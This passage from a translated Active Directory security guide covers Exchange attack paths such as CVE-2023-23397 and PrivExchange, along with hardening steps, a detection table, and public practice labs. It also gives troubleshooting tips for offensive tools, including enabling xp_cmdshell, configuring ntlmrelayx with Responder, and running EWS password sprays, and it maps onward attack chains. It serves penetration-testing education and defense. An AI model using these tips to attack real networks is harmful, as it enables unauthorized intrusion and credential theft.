CVE-2023-23397, disclosed in March 2023, is a flaw where **if Outlook sets a specific MAPI property (`PidLidReminderFileParameter`) to a UNC, it automatically attempts SMB authentication**. An attacker only needs to **send a malicious calendar notification by mail**, and the victim's Outlook sends a **Net-NTLMv2 hash** to the attacker's UNC.

```
Affected: Outlook on Windows (Microsoft 365 Apps, Outlook 2013~2019)
Defense: 2023-03 Microsoft updates + block SMB 445 outbound at the organization firewall
      + leverage the Protected Users group (NTLM prohibited) + run the CVE-2023-23397 audit script
```

Microsoft has published an [official mitigation guide and PowerShell audit script](https://aka.ms/CVE-2023-23397ScriptDoc). **Because this CVE is triggered "just by receiving mail"**, **blocking outbound 445** at the organization's email gateway is the lowest-cost, highest-effect defense.

### 4.5 PrivExchange (historical) — when Exchange had "Domain WriteDACL"

PrivExchange, disclosed by dirkjanm in 2019, exploited the fact that in default installations of Exchange 2010~2016, **the Exchange Windows Permissions group holds `WriteDACL` on the Domain object**, and **coerced NTLM authentication to the attacker via Exchange's own Push notification API**, relayed that authentication to LDAPS, and **granted DCSync to an arbitrary user** — that was the chain.

Since Microsoft's guidance from [KB4490059](https://learn.microsoft.com/en-us/security-updates/securityadvisories/2019/190011) onward, it has guided the **revocation of excessive ACEs on Exchange Windows Permissions**, and modern Exchange installations have this path closed by default. However, **because old domains may have past inherited ACEs remaining**, always re-verify in the ACL check (the [[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|ACL post]] §12).

### 4.6 Extended Protection, SerializedSecurityContext, Downgrade

The core of modern Exchange hardening:

1. **Extended Protection (EPA)** — Enable EPA on IIS bindings. **Exchange Server 2019 CU14 and later** enables it by default at Setup/upgrade, but Exchange 2016 and earlier 2019 CUs must not be assumed to be automatically applied. Microsoft provides a [PowerShell script (ExchangeExtendedProtectionManagement.ps1)](https://aka.ms/ExchangeEPDoc).
2. **SerializedSecurityContext** — Used when Autodiscover relays credentials to another server. Because there have been cases of it being abused as an attack vector, seal it off with **network segment separation + EPA application**.
3. **Downgrade blocking** — Enforce Modern Authentication, remove Basic Auth (authentication module settings per IIS site).
4. **SeriousSAM (CVE-2021-36934) host hardening** — This is not an Exchange-specific vulnerability but a Windows SAM/SYSTEM hive permissions issue. If the Exchange host is also an affected OS build, apply the security update and handle the VSS snapshot according to Microsoft's procedure. Do not consider it resolved just by upgrading Exchange SU/CU.

### 4.7 Detection

| Signal | Log | Pattern |
|---|---|---|
| Excessive EWS calls | IIS `W3SVC` log (`/EWS/Exchange.asmx`) | **Mass user enumeration**/**password spray** pattern from a single IP |
| Mass Autodiscover requests | `/Autodiscover/Autodiscover.xml` IIS log | Large volume of 404/401 that may be used for user enumeration |
| ProxyShell artifacts | ECP log (`HttpProxy\Autodiscover`), `.aspx` in aspnet Temp | Abnormal `.aspx` file creation + `powershell.exe` as a child process of `w3wp.exe` |
| CVE-2023-23397 trigger | Audit via Microsoft script | Mail with `PidLidReminderFileParameter` UNC specified |
| PrivExchange-type | AD audit 5136 | Exchange account modifies ACE on the Domain object |
| Malicious notification mail delivery | MessageTracking (`RECEIVE`, `DELIVER`) | Correlation analysis of the message ID, sender, recipient, and delivery path found by the audit script |
| Server code execution | Security 4688, System 7045, PowerShell 4104 | Child processes/service creation of `w3wp.exe`/`MSExchange*` |

- Reference: [Microsoft — Exchange MessageTracking log overview](https://learn.microsoft.com/en-us/exchange/mail-flow/transport-logs/message-tracking), [Exchange Server Health Checker](https://learn.microsoft.com/en-us/exchange/support/health-checker/health-checker).

### 4.8 Errors and failure judgment

| Message/phenomenon | Cause | Safe judgment |
|---|---|---|
| EWS/Autodiscover keeps returning 401 | Modern Auth/EPA, wrong URL, or account lockout policy | Stop the spray and check IIS sub-status codes and authentication policy |
| EPA script warns of incompatibility | TLS-terminating proxy, hybrid agent, or CU prerequisites not met | Do not force-apply; take prerequisite measures according to the Microsoft support matrix |
| CVE-2023-23397 audit result is 0 | Patch/cleanup complete, or search scope insufficient | Record the date, mailbox scope, and script version and re-verify |

### 4.9 Sources (Exchange)

- Microsoft Learn — [Exchange Extended Protection](https://learn.microsoft.com/en-us/exchange/plan-and-deploy/post-installation-tasks/security-best-practices/extended-protection), [Message Tracking](https://learn.microsoft.com/en-us/exchange/mail-flow/transport-logs/message-tracking), [CVE-2023-23397 guide](https://msrc.microsoft.com/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/), [CVE-2021-36934 mitigation](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2021-36934), [Health Checker](https://learn.microsoft.com/en-us/exchange/support/health-checker/health-checker)
- dirkjanm — [PrivExchange](https://dirkjanm.io/abusing-exchange-one-api-call-away-from-domain-admin/)
- DEVCORE — [ProxyLogon/ProxyShell series](https://devco.re/blog/2021/08/06/a-new-attack-surface-on-MS-exchange-part-1-ProxyLogon/)
- dafthack — [MailSniper](https://github.com/dafthack/MailSniper)
- Microsoft Security Response Center — [Exchange security blog](https://msrc.microsoft.com/blog/categories/exchange/)

---

## 5. Common Errors and Common Pitfalls

| Situation | Common error | Cause/fix |
|---|---|---|
| SCCM policy request rejected | `Policy requested by unknown client` | Client not registered with the SMS Provider → use SharpSCCM's `local register` flow |
| ntlmrelayx receives nothing | `No one authenticated` | HTTP/SMB listener port conflict; when running alongside Responder, set SMB/HTTP=Off in Responder.conf |
| xp_cmdshell disabled | `Ad hoc updates ... not allowed` | Enable `sp_configure 'show advanced options'` first |
| CLR load rejected | `Assembly ... is not authorized` | SQL Server 2017+ `clr strict security=1` — in that environment, giving up on execution is normal |
| Linked Server chain fails | `remote procedure`-type messages | RPC Out disabled, or one hop in the chain has no local login mapping |
| Exchange EWS fails | All `401 Unauthorized` look identical | Spraying without knowing the **account lockout threshold** → stop immediately, check the policy, and adjust |
| mitm6 has little effect | Clients don't pick up the attacker's DNS | The organization has **DHCPv6 disabled** or applies RA Guard — consider other vectors |

---

## 6. Lab Environment (Public Labs)

| Environment | Techniques covered | Notes |
|---|---|---|
| [GOAD](https://github.com/Orange-Cyberdefense/GOAD) | NTLM relay, ACL, Linked Server (MSSQL) | Can be scaled down with GOAD-Light |
| [Misconfiguration-Manager + public guide](https://github.com/subat0mik/Misconfiguration-Manager) | Full SCCM attack coverage — SharpSCCM/SCCMHunter practice | Use the Microsoft Evaluation Center trial for SCCM lab builds |
| [HTB — Escape](https://www.hackthebox.com/machines/Escape) | Capture NetNTLMv2 via MSSQL `xp_dirtree` → DB sysadmin → AD CS | Retired machine |
| [HTB — Querier](https://www.hackthebox.com/machines/Querier) | SSRS macro → MSSQL service account → DB privilege escalation | Retired machine |
| [HTB — Giddy](https://www.hackthebox.com/machines/Giddy) | MSSQL SQLi → leak service account hash via `xp_dirtree` | Retired machine |
| [HTB — Reel](https://www.hackthebox.com/machines/Reel) | Outlook phishing → Exchange EWS → AD | Retired machine |
| [TryHackMe — Attacktive Directory, Enterprise](https://tryhackme.com/) | AD basics + MSSQL/EWS combination | For beginners |

Even in labs, be sure to **revert and record any changes to configuration values (`sp_configure`, `clr enabled`, `TRUSTWORTHY`), ACE changes, WSUS update approvals, and SCCM policy modifications**. Differences in observation and demonstration reproducibility compared to production environments depend most heavily on **"the service's CU level, Enhanced HTTP/EPA, signing settings, and network isolation level"**.

---

## 7. Attacks Leading to the Next Steps

- **Connection via authentication/relay**: The NTLM of the SCCM client push installation account, the Net-NTLMv2 leaked via Exchange CVE-2023-23397, and the service account hashes collected via MSSQL `xp_dirtree` all connect immediately to the **RBCD/Shadow Credentials/ESC8 chain** of the [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|relay post]].
- **Connection via ACL and DCSync**: In organizations where PrivExchange traces remain, the Exchange service account may have an inherited **ACE on the Domain object**, so be sure to search for **residual ACEs** using the ACL audit flow in the [[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|ACL post]] §12.
- **Connection with AD CS**: After an SCCM Hierarchy Takeover, enumerate templates and Web Enrollments on the site server where **ESC1/ESC8** from the [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|AD CS post]] §3 are possible. There are still many installations where SCCM and AD CS coexist on the same host.
- **Leading to Kerberos tickets**: If the MSSQL service account is a domain user with an SPN registered, **Kerberoast** enables offline cracking. For the detailed flow, see the [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Kerberos ticket post]] §2.
- **Toward the forest boundary**: If SCCM and Exchange are in the **central forest** and hold the site servers of child domains, this connects to the **forest trust/Entra hybrid** topics of the follow-up post.

---

- Source collection: [Misconfiguration-Manager](https://github.com/subat0mik/Misconfiguration-Manager), [SharpSCCM](https://github.com/Mayyhem/SharpSCCM), [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), [cmloot](https://github.com/shelltrail/cmloot), [PXEThief](https://github.com/MWR-CyberSec/PXEThief), [SpecterOps SCCM series](https://posts.specterops.io/tagged/sccm), [CISA AA23-347A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-347a), [Microsoft Learn — Enhanced HTTP](https://learn.microsoft.com/en-us/mem/configmgr/core/plan-design/hierarchy/enhanced-http), [SharpWSUS](https://github.com/nettitude/SharpWSUS), [PyWSUS](https://github.com/GoSecure/pywsus), [WSUSpect whitepaper (Context IS)](https://labs.withsecure.com/publications/wsuspect-whitepaper), [SQLRecon](https://github.com/skahwah/SQLRecon), [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL), [Impacket](https://github.com/fortra/impacket), [NetExec](https://github.com/Pennyw0rth/NetExec), [MailSniper](https://github.com/dafthack/MailSniper), [dirkjanm PrivExchange](https://dirkjanm.io/abusing-exchange-one-api-call-away-from-domain-admin/), [DEVCORE ProxyShell](https://devco.re/blog/2021/08/06/a-new-attack-surface-on-MS-exchange-part-1-ProxyLogon/), [Microsoft Learn — SQL Server Audit](https://learn.microsoft.com/en-us/sql/relational-databases/security/auditing/sql-server-audit-database-engine), [Microsoft Learn — Exchange Extended Protection](https://learn.microsoft.com/en-us/exchange/plan-and-deploy/post-installation-tasks/security-best-practices/extended-protection), [CVE-2023-23397 guide](https://msrc.microsoft.com/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)